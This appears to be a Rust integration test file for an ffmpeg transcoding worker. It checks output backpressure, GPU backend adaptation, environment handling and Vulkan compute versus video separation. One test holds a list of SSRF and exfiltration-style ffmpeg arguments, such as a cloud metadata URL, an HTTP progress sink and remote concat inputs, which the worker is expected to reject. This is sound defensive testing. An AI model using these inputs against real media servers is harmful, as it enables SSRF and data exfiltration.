        .expect("run af-transcode capabilities with worker max jobs");
    assert!(
        out_custom.status.success(),
        "capabilities CLI custom max jobs failed"
    );
    let parsed_custom: TranscodeCapabilities =
        serde_json::from_slice(&out_custom.stdout).expect("valid custom capabilities JSON");
    assert_eq!(parsed_custom.worker_max_jobs, Some(12));
}

#[tokio::test]
async fn worker_streams_high_volume_output_across_64_frame_backpressure_boundary() {
    let dir = TempDir::new("backpressure");
    let worker_sock = dir.path().join("worker.sock");
    // Emit > 5 MiB (> 80 x 64 KiB chunks, exceeding the 64-frame bounded channel) across stdout.
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\ndd if=/dev/zero bs=65536 count=96 status=none\nprintf 'DONE_ERR\\n' >&2\nexit 0\n",
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let mut stream = UnixStream::connect(&worker_sock).await.unwrap();
    write_frame(
        &mut stream,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/big.mkv".into(),
                "/var/cache/jellyfin/transcodes/out.m3u8".into(),
            ],
            cwd: dir.path().to_string_lossy().into_owned(),
            env_subset: vec![],
        }),
    )
    .await
    .unwrap();
    assert_eq!(read_frame(&mut stream).await.unwrap(), Some(Frame::Started));

    let mut total_stdout_bytes = 0usize;
    let mut stderr_buf = Vec::new();
    let mut exit_code = None;
    while let Some(frame) = read_frame(&mut stream).await.unwrap() {
        match frame {
            Frame::Stdout(b) => total_stdout_bytes += b.len(),
            Frame::Stderr(b) => stderr_buf.extend_from_slice(&b),
            Frame::Exit(code) => {
                exit_code = Some(code);
                break;
            }
            other => panic!("unexpected frame: {other:?}"),
        }
    }

    assert_eq!(exit_code, Some(0));
    assert_eq!(total_stdout_bytes, 96 * 65536);
    assert_eq!(String::from_utf8_lossy(&stderr_buf), "DONE_ERR\n");

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_rejects_network_protocols_and_widened_whitelist_without_spawning_ffmpeg() {
    let dir = TempDir::new("ssrf-reject");
    let worker_sock = dir.path().join("worker.sock");
    let sentinel = dir.path().join("ffmpeg-spawned");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        &format!("#!/bin/sh\ntouch '{}'\nexit 0\n", sentinel.display()),
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let rejected_cases: &[(&str, &[&str])] = &[
        (
            "http input",
            &["-i", "http://169.254.169.254/latest/meta-data", "out.m3u8"],
        ),
        (
            "https input",
            &["-i", "https://example.com/live.m3u8", "out.m3u8"],
        ),
        (
            "rtsp input",
            &["-i", "rtsp://10.0.0.1:554/stream", "out.m3u8"],
        ),
        (
            "unix socket input",
            &["-i", "unix:/run/aetherflow/runner.sock", "out.m3u8"],
        ),
        (
            "nested subfile http",
            &[
                "-i",
                "subfile,,start,0,end,64,,:http://127.0.0.1/x",
                "out.m3u8",
            ],
        ),
        (
            "concat remote",
            &[
                "-i",
                "concat:/srv/media/a.ts|http://127.0.0.1/b.ts",
                "out.m3u8",
            ],
        ),
        (
            "positional udp output",
            &[
                "-i",
                "/srv/media/a.mkv",
                "-f",
                "mpegts",
                "udp://10.0.0.1:1234",
            ],
        ),
        (
            "progress http exfil",
            &[
                "-i",
                "/srv/media/a.mkv",
                "-progress",
                "http://127.0.0.1/p",
                "out.m3u8",
            ],
        ),
        (
            "lavfi movie SSRF",
            &[
                "-f",
                "lavfi",
                "-i",
                r"movie=http\://127.0.0.1/a.mp4",
                "out.m3u8",
            ],
        ),
        (
            "caller widens protocol_whitelist",
            &[
                "-protocol_whitelist",
                "file,http,https,tcp,tls",
                "-i",
                "/srv/media/a.m3u8",
                "out.m3u8",
            ],
        ),
        (
            "caller protocol_whitelist unix",
            &[
                "-protocol_whitelist",
                "file,unix",
                "-i",
                "/srv/media/a.mkv",
                "out.m3u8",
            ],
        ),
        (
            "caller protocol_whitelist all",
            &[
                "-protocol_whitelist",
                "all",
                "-i",
                "/srv/media/a.mkv",
                "out.m3u8",
            ],
        ),
    ];

    for (name, raw_args) in rejected_cases {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: raw_args.iter().map(|a| (*a).to_string()).collect(),
                cwd: dir.path().to_string_lossy().into_owned(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "case '{name}' must be rejected with InvalidRequest, got {reply:?}"
        );
    }

    assert!(
        !sentinel.exists(),
        "real ffmpeg must NEVER be spawned for SSRF/network-protocol requests"
    );

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_injects_local_whitelist_per_input_and_clamps_untrusted_and_symlinked_cwd() {
    let dir = TempDir::new("cwd-wl");
    let worker_sock = dir.path().join("worker.sock");
    let allowed_sub = dir.path().join("sub");
    fs::create_dir(&allowed_sub).unwrap();
    let escape_symlink = dir.path().join("escape-to-etc");
    symlink("/etc", &escape_symlink).unwrap();

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\nprintf 'PWD:%s\\n' \"$(pwd -P)\"\nprintf 'ARG:%s\\n' \"$@\"\n",
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.allowed_cwd_roots = Some(vec![allowed_sub.clone()]);
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let run_job = |args: Vec<String>, cwd: String| {
        let sock = worker_sock.clone();
        async move {
            let mut s = UnixStream::connect(&sock).await.unwrap();
            write_frame(
                &mut s,
                &Frame::Start(StartRequest {
                    args,
                    cwd,
                    env_subset: vec![],
                }),
            )
            .await
            .unwrap();
            assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
            let mut out = Vec::new();
            while let Some(frame) = read_frame(&mut s).await.unwrap() {
                match frame {
                    Frame::Stdout(b) => out.extend_from_slice(&b),
                    Frame::Exit(code) => {
                        assert_eq!(code, 0);
                        break;
                    }
                    other => panic!("unexpected frame: {other:?}"),
                }
            }
            String::from_utf8_lossy(&out).into_owned()
        }
    };

    let canonical_empty_cwd = fs::canonicalize(dir.path().join("empty-cwd")).unwrap();
    let canonical_sub = fs::canonicalize(&allowed_sub).unwrap();

    // 1. Out-of-root cwd (`/`) is clamped to read-only `empty-cwd`; multi-input receives whitelist before EACH `-i`.
    let out_root = run_job(
        vec![
            "-protocol_whitelist".into(),
            "file,pipe".into(),
            "-i".into(),
            "/media/Movie: Part 1.mkv".into(),
            "-i".into(),
            "file:///media/sub.srt".into(),
            "-c:v".into(),
            "libx264".into(),
            "/var/cache/jellyfin/transcodes/out.m3u8".into(),
        ],
        "/".to_string(),
    )
    .await;
    let lines: Vec<&str> = out_root.lines().collect();
    assert_eq!(lines[0], format!("PWD:{}", canonical_empty_cwd.display()));
    assert_eq!(
        &lines[1..],
        &[
            "ARG:-protocol_whitelist",
            "ARG:file,pipe",
            "ARG:-i",
            "ARG:/media/Movie: Part 1.mkv",
            "ARG:-protocol_whitelist",
            &format!("ARG:{WORKER_LOCAL_PROTOCOL_WHITELIST}"),
            "ARG:-i",
            "ARG:file:///media/sub.srt",
            "ARG:-c:v",
            "ARG:libx264",
            "ARG:/var/cache/jellyfin/transcodes/out.m3u8",
        ]
    );

    // 2. Symlink escape (`dir/escape-to-etc -> /etc`) is canonicalized and clamped to read-only `empty-cwd`.
    let out_sym = run_job(
        vec![
            "-i".into(),
            "/srv/media/a.mkv".into(),
            "/var/cache/jellyfin/transcodes/out.m3u8".into(),
        ],
        escape_symlink.to_string_lossy().into_owned(),
    )
    .await;
    assert_eq!(
        out_sym.lines().next(),
        Some(format!("PWD:{}", canonical_empty_cwd.display()).as_str())
    );

    // 3. Allowed subdirectory inside explicit `allowed_cwd_roots` is preserved.
    let out_sub = run_job(
        vec!["-i".into(), "/srv/media/a.mkv".into(), "out.m3u8".into()],
        allowed_sub.to_string_lossy().into_owned(),
    )
    .await;
    assert_eq!(
        out_sub.lines().next(),
        Some(format!("PWD:{}", canonical_sub.display()).as_str())
    );

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_backend_adaptation_thread_cap_vulkan_opt_and_env_invariants() {
    use af_transcode::config::{BackendAdaptMode, ENV_WORKER_SOCKET};

    let dir = TempDir::new("adapt-opt");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\nprintf 'ARG:%s\\n' \"$@\"\n",
    );

    let run_worker_args = |sock: PathBuf, args: Vec<String>, cwd: String| async move {
        let mut s = UnixStream::connect(&sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args,
                cwd,
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        let first = read_frame(&mut s).await.unwrap().expect("first frame");
        match first {
            Frame::Started => {
                let mut out = Vec::new();
                while let Some(frame) = read_frame(&mut s).await.unwrap() {
                    match frame {
                        Frame::Stdout(b) => out.extend_from_slice(&b),
                        Frame::Exit(code) => {
                            assert_eq!(code, 0);
                            break;
                        }
                        other => panic!("unexpected frame: {other:?}"),
                    }
                }
                Ok(String::from_utf8_lossy(&out)
                    .lines()
                    .filter_map(|l| l.strip_prefix("ARG:"))
                    .map(ToString::to_string)
                    .collect::<Vec<_>>())
            }
            Frame::Error { kind, message } => Err((kind, message)),
            other => panic!("unexpected initial reply: {other:?}"),
        }
    };

    // 1. AMD-only worker with Gpu adaptation + thread cap 4 + Vulkan tonemap optimization.
    let work_dir = dir.path().join("work");
    fs::create_dir(&work_dir).unwrap();
    let amd_sock = dir.path().join("amd.sock");
    let mut amd_cfg = WorkerConfig::for_paths(amd_sock.clone(), fake_ffmpeg.clone());
    amd_cfg.allowed_cwd_roots = Some(vec![work_dir.clone()]);
    amd_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    amd_cfg.adapt_backend_mode = BackendAdaptMode::Gpu;
    amd_cfg.ffmpeg_max_threads = Some(4);
    amd_cfg.optimize_vulkan_tonemap = true;
    let (amd_shutdown, amd_worker) = start_fixture_worker(amd_cfg).await;

    let cwd = work_dir.to_string_lossy().into_owned();

    // 1a. QSV job adapts to VA-API on AMD node, strips QSV-only flags, caps threads, injects whitelist.
    let qsv_adapted = run_worker_args(
        amd_sock.clone(),
        vec![
            "-init_hw_device".into(),
            "vaapi=va:/dev/dri/renderD129,driver=iHD".into(),
            "-init_hw_device".into(),
            "qsv=qs@va".into(),
            "-filter_hw_device".into(),
            "qs".into(),
            "-hwaccel".into(),
            "qsv".into(),
            "-hwaccel_output_format".into(),
            "qsv".into(),
            "-c:v".into(),
            "hevc_qsv".into(),
            "-i".into(),
            "/srv/media/in.mkv".into(),
            "-vf".into(),
            "vpp_qsv=w=1920:h=1080:format=nv12".into(),
            "-c:v".into(),
            "h264_qsv".into(),
            "-preset".into(),
            "faster".into(),
            "-global_quality".into(),
            "20".into(),
            "-threads".into(),
            "0".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("QSV job should adapt on AMD");
    assert_eq!(
        qsv_adapted,
        vec![
            "-init_hw_device",
            "vaapi=va:/dev/dri/renderD128",
            "-filter_hw_device",
            "va",
            "-hwaccel",
            "vaapi",
            "-hwaccel_output_format",
            "vaapi",
            "-c:v",
            "hevc",
            "-threads",
            "4",
            "-protocol_whitelist",
            WORKER_LOCAL_PROTOCOL_WHITELIST,
            "-i",
            "/srv/media/in.mkv",
            "-vf",
            "scale_vaapi=w=1920:h=1080:format=nv12",
            "-c:v",
            "h264_vaapi",
            "-qp",
            "20",
            "-threads",
            "4",
            "out.m3u8",
        ]
    );

    // 1b. Unadaptable QSV vpp_qsv=tonemap=1 fails with DeviceUnavailable.
    let bad_qsv = run_worker_args(
        amd_sock.clone(),
        vec![
            "-qsv_device".into(),
            "/dev/dri/renderD128".into(),
            "-i".into(),
            "/srv/media/hdr.mkv".into(),
            "-vf".into(),
            "vpp_qsv=tonemap=1:format=nv12".into(),
            "-c:v".into(),
            "h264_qsv".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await;
    assert!(matches!(bad_qsv, Err((ErrorKind::DeviceUnavailable, _))));

    // 1c. VA-API + Vulkan libplacebo job receives scale_vaapi pre-scaling before hwmap.
    let vk_opt = run_worker_args(
        amd_sock.clone(),
        vec![
            "-init_hw_device".into(),
            "vaapi=va:/dev/dri/renderD128".into(),
            "-init_hw_device".into(),
            "vulkan=vk@va".into(),
            "-filter_hw_device".into(),
            "va".into(),
            "-hwaccel".into(),
            "vaapi".into(),
            "-hwaccel_output_format".into(),
            "vaapi".into(),
            "-i".into(),
            "/srv/media/hdr.mkv".into(),
            "-vf".into(),
            "hwmap=derive_device=vulkan,libplacebo=w=1920:h=1080:tonemapping=bt.2390:format=nv12,hwmap=derive_device=vaapi:reverse=1".into(),
            "-c:v".into(),
            "h264_vaapi".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("VA-API + Vulkan job should succeed");
    assert!(vk_opt.iter().any(|a| a.starts_with(
        "scale_vaapi=w=1920:h=1080:format=p010,hwmap=derive_device=vulkan,libplacebo="
    )));

    // 1d. Caller env_subset still rejects newly added worker GPU vars (e.g. RUSTICL_ENABLE).
    for forbidden_caller_env in [
        ("RUSTICL_ENABLE", "radeonsi"),
        ("RADV_PERFTEST", "video_decode"),
        ("MESA_SHADER_CACHE_DIR", "/tmp/shader-cache"),
        ("MESA_SHADER_CACHE_MAX_SIZE", "512M"),
        ("VK_DRIVER_FILES", "/usr/share/vulkan/icd.d/radeon_icd.json"),
        ("OCL_ICD_VENDORS", "/etc/OpenCL/vendors"),
    ] {
        let mut s = UnixStream::connect(&amd_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec!["-i".into(), "/srv/media/a.mkv".into(), "out.m3u8".into()],
                cwd: cwd.clone(),
                env_subset: vec![(forbidden_caller_env.0.into(), forbidden_caller_env.1.into())],
            }),
        )
        .await
        .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "caller env {} must be rejected with InvalidRequest",
            forbidden_caller_env.0
        );
    }

    let _ = amd_shutdown.send(());
    let _ = amd_worker.await;

    // 2. Intel worker with PreferQsv upgrades clean VA-API job to QSV.
    let intel_sock = dir.path().join("intel.sock");
    let mut intel_cfg = WorkerConfig::for_paths(intel_sock.clone(), fake_ffmpeg.clone());
    intel_cfg.allowed_cwd_roots = Some(vec![work_dir.clone()]);
    intel_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD129"),
        vendor_id: Some("0x8086".to_string()),
    }]);
    intel_cfg.adapt_backend_mode = BackendAdaptMode::PreferQsv;
    let (intel_shutdown, intel_worker) = start_fixture_worker(intel_cfg).await;

    let qsv_upgraded = run_worker_args(
        intel_sock,
        vec![
            "-init_hw_device".into(),
            "vaapi=va:/dev/dri/renderD128".into(),
            "-filter_hw_device".into(),
            "va".into(),
            "-hwaccel".into(),
            "vaapi".into(),
            "-hwaccel_output_format".into(),
            "vaapi".into(),
            "-c:v".into(),
            "hevc".into(),
            "-i".into(),
            "/srv/media/in.mkv".into(),
            "-vf".into(),
            "scale_vaapi=w=1280:h=720:format=nv12".into(),
            "-c:v".into(),
            "h264_vaapi".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("PreferQsv should upgrade clean VA-API job");
    assert!(qsv_upgraded.contains(&"qsv=qs@va".to_string()));
    assert!(qsv_upgraded.contains(&"hevc_qsv".to_string()));
    assert!(qsv_upgraded.contains(&"h264_qsv".to_string()));
    assert!(qsv_upgraded.contains(&"scale_qsv=w=1280:h=720:format=nv12".to_string()));

    let _ = intel_shutdown.send(());
    let _ = intel_worker.await;

    // 3. CPU-only worker with All adapts VA-API H.264 to libx264, while still rejecting tonemap_vaapi.
    let cpu_sock = dir.path().join("cpu.sock");
    let mut cpu_cfg = WorkerConfig::for_paths(cpu_sock.clone(), fake_ffmpeg.clone());
    cpu_cfg.allowed_cwd_roots = Some(vec![work_dir.clone()]);
    cpu_cfg.render_nodes_override = Some(vec![]);
    cpu_cfg.adapt_backend_mode = BackendAdaptMode::All;
    let (cpu_shutdown, cpu_worker) = start_fixture_worker(cpu_cfg).await;

    let cpu_adapted = run_worker_args(
        cpu_sock.clone(),
        vec![
            "-vaapi_device".into(),
            "/dev/dri/renderD128".into(),
            "-hwaccel".into(),
            "vaapi".into(),
            "-i".into(),
            "/srv/media/in.mkv".into(),
            "-vf".into(),
            "scale_vaapi=w=1280:h=720:format=nv12".into(),
            "-c:v".into(),
            "h264_vaapi".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("All mode should adapt VA-API H.264 to CPU");
    assert_eq!(
        cpu_adapted,
        vec![
            "-protocol_whitelist",
            WORKER_LOCAL_PROTOCOL_WHITELIST,
            "-i",
            "/srv/media/in.mkv",
            "-vf",
            "scale=w=1280:h=720,format=yuv420p",
            "-c:v",
            "libx264",
            "-preset",
            "veryfast",
            "out.m3u8",
        ]
    );

    let cpu_tonemap_err = run_worker_args(
        cpu_sock,
        vec![
            "-vaapi_device".into(),
            "/dev/dri/renderD128".into(),
            "-i".into(),
            "/srv/media/hdr.mkv".into(),
            "-vf".into(),
            "tonemap_vaapi=format=nv12".into(),
            "-c:v".into(),
            "h264_vaapi".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await;
    assert!(matches!(
        cpu_tonemap_err,
        Err((ErrorKind::DeviceUnavailable, _))
    ));

    let _ = cpu_shutdown.send(());
    let _ = cpu_worker.await;

    // 3b. Operator encoder tuning: AF_TRANSCODE_CPU_PRESET replaces the default x264 preset when a
    // worker adapts Jellyfin's software-decode job (`hwupload_vaapi`) to CPU, and
    // AF_TRANSCODE_VAAPI_BFRAMES caps B-frames on jobs the worker still encodes with VA-API.
    let tuned_cpu_sock = dir.path().join("tuned-cpu.sock");
    let mut tuned_cpu_cfg = WorkerConfig::for_paths(tuned_cpu_sock.clone(), fake_ffmpeg.clone());
    tuned_cpu_cfg.allowed_cwd_roots = Some(vec![work_dir.clone()]);
    tuned_cpu_cfg.render_nodes_override = Some(vec![]);
    tuned_cpu_cfg.adapt_backend_mode = BackendAdaptMode::All;
    tuned_cpu_cfg.cpu_preset = Some("superfast".to_string());
    tuned_cpu_cfg.vaapi_max_bframes = Some(0);
    let (tuned_cpu_shutdown, tuned_cpu_worker) = start_fixture_worker(tuned_cpu_cfg).await;
    let software_decode_adapted = run_worker_args(
        tuned_cpu_sock,
        vec![
            "-init_hw_device".into(),
            "drm=dr:/dev/dri/renderD128".into(),
            "-init_hw_device".into(),
            "vaapi=va@dr".into(),
            "-filter_hw_device".into(),
            "va".into(),
            "-i".into(),
            "/srv/media/in.mkv".into(),
            "-codec:v:0".into(),
            "h264_vaapi".into(),
            "-vf".into(),
            "setparams=color_primaries=bt709,scale=1280:-2,format=nv12,hwupload_vaapi".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("All mode should adapt Jellyfin's software-decode VA-API job to CPU");
    assert_eq!(
        software_decode_adapted,
        vec![
            "-protocol_whitelist",
            WORKER_LOCAL_PROTOCOL_WHITELIST,
            "-i",
            "/srv/media/in.mkv",
            "-codec:v:0",
            "libx264",
            "-preset",
            "superfast",
            "-vf",
            "setparams=color_primaries=bt709,scale=1280:-2,format=nv12",
            "out.m3u8",
        ]
    );
    let _ = tuned_cpu_shutdown.send(());
    let _ = tuned_cpu_worker.await;

    let tuned_amd_sock = dir.path().join("tuned-amd.sock");
    let mut tuned_amd_cfg = WorkerConfig::for_paths(tuned_amd_sock.clone(), fake_ffmpeg);
    tuned_amd_cfg.allowed_cwd_roots = Some(vec![work_dir.clone()]);
    tuned_amd_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    tuned_amd_cfg.adapt_backend_mode = BackendAdaptMode::Gpu;
    tuned_amd_cfg.vaapi_max_bframes = Some(0);
    let (tuned_amd_shutdown, tuned_amd_worker) = start_fixture_worker(tuned_amd_cfg).await;
    let vaapi_capped = run_worker_args(
        tuned_amd_sock,
        vec![
            "-init_hw_device".into(),
            "vaapi=va:/dev/dri/renderD128".into(),
            "-filter_hw_device".into(),
            "va".into(),
            "-hwaccel".into(),
            "vaapi".into(),
            "-hwaccel_output_format".into(),
            "vaapi".into(),
            "-i".into(),
            "/srv/media/in.mkv".into(),
            "-codec:v:0".into(),
            "h264_vaapi".into(),
            "-vf".into(),
            "scale_vaapi=w=1280:h=720:format=nv12".into(),
            "out.m3u8".into(),
        ],
        cwd.clone(),
    )
    .await
    .expect("native VA-API job should run with the B-frame cap");
    assert_eq!(
        vaapi_capped,
        vec![
            "-init_hw_device",
            "vaapi=va:/dev/dri/renderD128",
            "-filter_hw_device",
            "va",
            "-hwaccel",
            "vaapi",
            "-hwaccel_output_format",
            "vaapi",
            "-protocol_whitelist",
            WORKER_LOCAL_PROTOCOL_WHITELIST,
            "-i",
            "/srv/media/in.mkv",
            "-codec:v:0",
            "h264_vaapi",
            "-bf:v:0",
            "0",
            "-vf",
            "scale_vaapi=w=1280:h=720:format=nv12",
            "out.m3u8",
        ]
    );
    let _ = tuned_amd_shutdown.send(());
    let _ = tuned_amd_worker.await;

    // 4. Real `af-transcode worker` subprocess passes worker-local GPU env vars and creates MESA_SHADER_CACHE_DIR.
    let env_sock = dir.path().join("env-worker.sock");
    let shader_cache = dir.path().join("mesa-cache/sub");
    let env_ffmpeg = write_executable_script(
        dir.path(),
        "env-ffmpeg",
        "#!/bin/sh\nprintf 'RUSTICL=%s\\nRADV=%s\\nCACHE=%s\\nCACHE_MAX=%s\\n' \"$RUSTICL_ENABLE\" \"$RADV_PERFTEST\" \"$MESA_SHADER_CACHE_DIR\" \"$MESA_SHADER_CACHE_MAX_SIZE\"\n",
    );
    let mut worker_proc = StdCommand::new(af_transcode_bin())
        .arg("worker")
        .env(ENV_WORKER_SOCKET, &env_sock)
        .env(ENV_REAL_FFMPEG, &env_ffmpeg)
        .env("RUSTICL_ENABLE", "radeonsi")
        .env("RADV_PERFTEST", "video_decode,video_encode")
        .env("MESA_SHADER_CACHE_DIR", &shader_cache)
        .env("MESA_SHADER_CACHE_MAX_SIZE", "512M")
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn af-transcode worker");

    let wait_deadline = Instant::now() + Duration::from_secs(3);
    while !env_sock.exists() && Instant::now() < wait_deadline {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(env_sock.exists(), "worker socket did not appear in time");

    let mut s = UnixStream::connect(&env_sock).await.unwrap();
    write_frame(
        &mut s,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/in.mkv".into(),
                "/var/cache/jellyfin/transcodes/out.m3u8".into(),
            ],
            cwd,
            env_subset: vec![],
        }),
    )
    .await
    .unwrap();
    assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
    let mut env_out = Vec::new();
    while let Some(frame) = read_frame(&mut s).await.unwrap() {
        match frame {
            Frame::Stdout(b) => env_out.extend_from_slice(&b),
            Frame::Exit(code) => {
                assert_eq!(code, 0);
                break;
            }
            other => panic!("unexpected frame: {other:?}"),
        }
    }
    let env_text = String::from_utf8_lossy(&env_out);
    assert!(env_text.contains("RUSTICL=radeonsi\n"), "got: {env_text}");
    assert!(
        env_text.contains("RADV=video_decode,video_encode\n"),
        "got: {env_text}"
    );
    assert!(
        env_text.contains(&format!("CACHE={}\n", shader_cache.display())),
        "got: {env_text}"
    );
    assert!(env_text.contains("CACHE_MAX=512M\n"), "got: {env_text}");
    assert!(
        shader_cache.is_dir(),
        "worker must create clean absolute MESA_SHADER_CACHE_DIR"
    );

    let _ = kill(Pid::from_raw(worker_proc.id() as i32), Signal::SIGTERM);
    let _ = worker_proc.wait();
}

#[tokio::test]
async fn worker_and_shim_enforce_vulkan_compute_vs_video_separation_and_local_tonemap_opt() {
    use af_transcode::config::{
        BackendAdaptMode, ENV_WORKER_OPTIMIZE_VULKAN_TONEMAP, ENV_WORKER_VULKAN_COMPUTE,
    };

    let dir = TempDir::new("vk-sep");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\nprintf 'ARG:%s\\n' \"$@\"\n",
    );
    let cwd = dir.path().to_string_lossy().into_owned();

    let run_worker_args = |sock: PathBuf, args: Vec<String>, cwd: String| async move {
        let mut s = UnixStream::connect(&sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args,
                cwd,
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        let first = read_frame(&mut s).await.unwrap().expect("first frame");
        match first {
            Frame::Started => {
                let mut out = Vec::new();
                while let Some(frame) = read_frame(&mut s).await.unwrap() {
                    match frame {
                        Frame::Stdout(b) => out.extend_from_slice(&b),
                        Frame::Exit(code) => {
                            assert_eq!(code, 0);
                            break;
                        }
                        other => panic!("unexpected frame: {other:?}"),
                    }
                }
                Ok(String::from_utf8_lossy(&out)
                    .lines()
                    .filter_map(|l| l.strip_prefix("ARG:"))
                    .map(ToString::to_string)
                    .collect::<Vec<_>>())
            }
            Frame::Error { kind, message } => Err((kind, message)),
            other => panic!("unexpected initial reply: {other:?}"),
        }
    };

    let hdr_tonemap_args = vec![
        "-init_hw_device".to_string(),
        "vaapi=va:/dev/dri/renderD128".to_string(),
        "-init_hw_device".to_string(),
        "vulkan=vk@va".to_string(),
        "-filter_hw_device".to_string(),
        "va".to_string(),
        "-hwaccel".to_string(),
        "vaapi".to_string(),
        "-hwaccel_output_format".to_string(),
        "vaapi".to_string(),
        "-c:v".to_string(),
        "hevc".to_string(),
        "-i".to_string(),
        "/srv/media/hdr.mkv".to_string(),
        "-vf".to_string(),
        "hwmap=derive_device=vulkan,libplacebo=w=1920:h=1080:tonemapping=bt.2390:format=nv12,hwmap=derive_device=vaapi:reverse=1".to_string(),
        "-c:v".to_string(),
        "h264_vaapi".to_string(),
        "/var/cache/jellyfin/transcodes/out.m3u8".to_string(),
    ];

    let vk_video_args = vec![
        "-init_hw_device".to_string(),
        "vulkan=vk".to_string(),
        "-hwaccel".to_string(),
        "vulkan".to_string(),
        "-hwaccel_output_format".to_string(),
        "vulkan".to_string(),
        "-c:v".to_string(),
        "hevc".to_string(),
        "-i".to_string(),
        "/srv/media/clip.mkv".to_string(),
        "-c:v".to_string(),
        "h264_vulkan".to_string(),
        "/var/cache/jellyfin/transcodes/out.m3u8".to_string(),
    ];

    // 1. Off-mode worker with default vulkan_compute=true, vulkan_video=false:
    //    HDR Vulkan Compute succeeds; Vulkan Video fails closed with DeviceUnavailable.
    let off_sock = dir.path().join("off.sock");
    let mut off_cfg = WorkerConfig::for_paths(off_sock.clone(), fake_ffmpeg.clone());
    off_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    off_cfg.optimize_vulkan_tonemap = true;
    let (off_shutdown, off_worker) = start_fixture_worker(off_cfg).await;

    let ok_compute = run_worker_args(off_sock.clone(), hdr_tonemap_args.clone(), cwd.clone())
        .await
        .expect("Vulkan Compute HDR tonemap must succeed with vulkan_video=false");
    assert!(ok_compute.iter().any(|a| a.starts_with(
        "scale_vaapi=w=1920:h=1080:format=p010,hwmap=derive_device=vulkan,libplacebo="
    )));

    let err_video = run_worker_args(off_sock, vk_video_args.clone(), cwd.clone()).await;
    assert!(matches!(err_video, Err((ErrorKind::DeviceUnavailable, _))));

    let _ = off_shutdown.send(());
    let _ = off_worker.await;

    // 2. Off-mode worker with vulkan_compute=false fails closed on Vulkan Compute jobs.
    let no_compute_sock = dir.path().join("nocompute.sock");
    let mut no_compute_cfg = WorkerConfig::for_paths(no_compute_sock.clone(), fake_ffmpeg.clone());
    no_compute_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    no_compute_cfg.vulkan_compute = false;
    no_compute_cfg.optimize_vulkan_tonemap = true;
    let (nc_shutdown, nc_worker) = start_fixture_worker(no_compute_cfg).await;

    let err_compute = run_worker_args(no_compute_sock, hdr_tonemap_args.clone(), cwd.clone()).await;
    assert!(matches!(
        err_compute,
        Err((ErrorKind::DeviceUnavailable, _))
    ));

    let _ = nc_shutdown.send(());
    let _ = nc_worker.await;

    // 2b. Off-mode worker with vulkan_compute=true but capabilities_override reporting
    //     vulkan_compute=Some(false) fails closed on Vulkan Compute jobs.
    let unavail_compute_sock = dir.path().join("unavailcompute.sock");
    let mut unavail_cfg =
        WorkerConfig::for_paths(unavail_compute_sock.clone(), fake_ffmpeg.clone());
